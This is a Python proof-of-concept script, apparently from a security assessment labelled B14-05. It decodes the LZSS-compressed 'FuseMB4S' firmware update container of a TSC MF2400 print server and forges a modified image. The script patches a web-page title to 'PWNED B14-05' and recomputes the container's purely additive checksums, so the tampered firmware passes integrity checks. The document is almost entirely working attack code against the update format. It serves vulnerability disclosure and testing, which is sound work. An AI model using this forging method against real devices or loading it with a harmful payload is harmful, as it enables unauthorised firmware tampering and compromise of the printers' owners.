#!/usr/bin/env python3
"""B14-05 - TSC MF2400 (MB4S) `FuseMB4S` update container: parser, forger and verifier (stdlib only).

Container layout of MB4S_VA2.12A.1_EZD.NEW (2,490,404 bytes):
  0x00  36 B  ASCII header  "FuseMB4S <Address>,<Length>,<CheckSum>,"
                                  Address / Length = 8 hex digits, CheckSum = 8 hex digits
  0x24   4 B  inner additive sum (LE32) of bytes [0x2C .. 0x2C+cmp_len)
  0x28   4 B  compressed length (LE32)  = 0x002591B6
  0x2C   4 B  "TS01"  + LZSS stream (4 KiB ring, 8 LSB-first flags, match 3..18)
  ...   zero padding up to 0x24+Length
The outer CheckSum is sum8() of every byte from 0x24 to the end of the file (no cryptography at all).

usage: fuse_forge.py info   <file.NEW>
       fuse_forge.py forge  <orig.NEW> <out.NEW>            # patch decoded string, re-sum
       fuse_forge.py badsum <orig.NEW> <out.NEW>            # patch decoded string, keep old sum
       fuse_forge.py decode <file.NEW|bin> <out.bin>
"""
import sys, struct, hashlib

ORIG_TITLE = b'Print Server'    # inside the HTTP template <TITLE><%model_name%> Print Server</TITLE>
EVIL_TITLE = b'PWNED B14-05'    # same length (12)


def decode(stream):
    """Return (decoded bytes, src) where src[i] = file offset of the literal that produced byte i, or None."""
    ring = bytearray(b' ' * 4078 + b'\0' * 18)
    pos, out, src = 4078, bytearray(), []
    i = 0
    data = stream
    while i < len(data) - 1:
        flags = data[i]
        i += 1
        for bit in range(8):
            if i == len(data):
                break
            if flags & (1 << bit):
                val = data[i]
                i += 1
                ring[pos] = val
                pos = (pos + 1) % 4096
                out.append(val)
                src.append(i - 1)
            else:
                if len(data) - i == 1:
                    break
                lo, hi = data[i:i + 2]
                i += 2
                s = lo + ((hi & 0xf0) << 4)
                for k in range((hi & 15) + 3):
                    val = ring[(s + k) % 4096]
                    ring[pos] = val
                    pos = (pos + 1) % 4096
                    out.append(val)
                    src.append(None)
    return bytes(out), src


def fields(b):
    hdr = b[:36].decode('latin1')
    addr_s, len_s, sum_s = hdr[9:17], hdr[18:26], hdr[27:35]
    inner, clen = struct.unpack_from('<II', b, 0x24)
    return dict(magic=hdr[:9], address=addr_s, length=len_s, checksum=sum_s, inner='%08X' % inner, clen=clen)


def resum(b):
    """Fix every integrity field the format has (all additive)."""
    b = bytearray(b)
    inner, clen = struct.unpack_from('<II', b, 0x24)
    struct.pack_into('<I', b, 0x24, sum(b[0x2C:0x2C + clen]) & 0xFFFFFFFF)
    b[27:35] = ('%08X' % (sum(b[0x24:]) & 0xFFFFFFFF)).encode()
    return bytes(b)


def forge(orig, fix_sum=True, base_off=0x30):
    """Patch the LZSS literals that decode to ORIG_TITLE, then (optionally) re-compute the sums."""
    inner, clen = struct.unpack_from('<II', orig, 0x24)
    stream = orig[0x30:0x30 + clen - 4]
    dec, src = decode(stream)
    off = dec.find(ORIG_TITLE)
    assert off >= 0 and dec.find(ORIG_TITLE, off + 1) < 0, 'title literal not unique'
    assert all(s is not None for s in src[off:off + len(ORIG_TITLE)]), 'title not stored as literals'
    foffs = [s + base_off for s in src[off:off + len(ORIG_TITLE)]]
    b = bytearray(orig)
    for f, c in zip(foffs, EVIL_TITLE):
        b[f] = c
    out = resum(bytes(b)) if fix_sum else bytes(b)
    return out, foffs, off


def info(path):
    b = open(path, 'rb').read()
    f = fields(b)
    print('file          : %s  (%d bytes)  sha256 %s' % (path, len(b), hashlib.sha256(b).hexdigest()))
    print('header        : %r' % b[:36])
    print('Address=%s Length=%s CheckSum=%s  inner(tag+stream)=%s  compressed_len=%d' % (f['address'], f['length'], f['checksum'], f['inner'], f['clen']))
    outer = sum(b[0x24:]) & 0xFFFFFFFF
    inner = sum(b[0x2C:0x2C + f['clen']]) & 0xFFFFFFFF
    print('sum8(0x24..end)        = %08X   header %s  -> %s' % (outer, f['checksum'], 'MATCH' if '%08X' % outer == f['checksum'] else 'MISMATCH'))
    print('sum8(0x2C..0x2C+clen)  = %08X   field  %s  -> %s' % (inner, f['inner'], 'MATCH' if '%08X' % inner == f['inner'] else 'MISMATCH'))


if __name__ == '__main__':
    cmd = sys.argv[1]
    if cmd == 'info':
        info(sys.argv[2])
    elif cmd in ('forge', 'badsum'):
        orig = open(sys.argv[2], 'rb').read()
        out, foffs, doff = forge(orig, fix_sum=(cmd == 'forge'))
        open(sys.argv[3], 'wb').write(out)
        print('decoded firmware offset of %r : 0x%X (VA 0x%08X)' % (ORIG_TITLE, doff, 0x20000000 + doff))
        print('patched %d literal bytes at file offsets 0x%X..0x%X -> %r' % (len(foffs), foffs[0], foffs[-1], EVIL_TITLE))
        print('wrote %s' % sys.argv[3])
        info(sys.argv[3])
    elif cmd == 'decode':
        b = open(sys.argv[2], 'rb').read()
        if b[:8] == b'FuseMB4S':
            clen = struct.unpack_from('<I', b, 0x28)[0]
            dec, _ = decode(b[0x30:0x30 + clen - 4])
        else:
            dec = b
        open(sys.argv[3], 'wb').write(dec)
        print('decoded %d bytes sha256 %s -> %s' % (len(dec), hashlib.sha256(dec).hexdigest(), sys.argv[3]))
